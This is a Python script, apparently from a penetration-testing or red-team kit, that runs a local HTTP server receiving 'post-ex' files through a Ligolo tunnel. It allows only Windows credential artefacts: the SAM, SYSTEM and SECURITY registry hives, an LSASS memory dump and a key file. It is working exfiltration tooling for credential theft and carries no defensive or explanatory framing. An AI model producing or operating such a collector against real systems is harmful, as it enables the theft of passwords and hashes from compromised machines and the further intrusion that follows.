#!/usr/bin/env python3
"""Receive a few post-ex files over a Ligolo HTTP listener into the current folder."""
from http.server import SimpleHTTPRequestHandler, HTTPServer
from pathlib import Path
import sys


class Upload(SimpleHTTPRequestHandler):
    def do_PUT(self):
        name = self.headers.get("X-Atlas-Name", "")
        if name not in {"sam", "sys", "sec", "lsass.dmp", "mk.txt"}:
            self.send_error(400, "Unexpected filename")
            return
        try:
            size = int(self.headers.get("Content-Length", "-1"))
        except ValueError:
            size = -1
        if size < 0 or size > 1_000_000_000:
            self.send_error(413, "Invalid upload size")
            return
        destination = Path.cwd() / name
        with destination.open("wb") as output:
            remaining = size
            while remaining:
                block = self.rfile.read(min(1024 * 1024, remaining))
                if not block:
                    destination.unlink(missing_ok=True)
                    self.send_error(400, "Incomplete upload")
                    return
                output.write(block)
                remaining -= len(block)
        self.send_response(201)
        self.end_headers()
        print(f"Saved {destination} ({size} bytes)", flush=True)


if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8081
    print(f"Serving files and receiving PUT uploads on 127.0.0.1:{port}", flush=True)
    HTTPServer(("127.0.0.1", port), Upload).serve_forever()
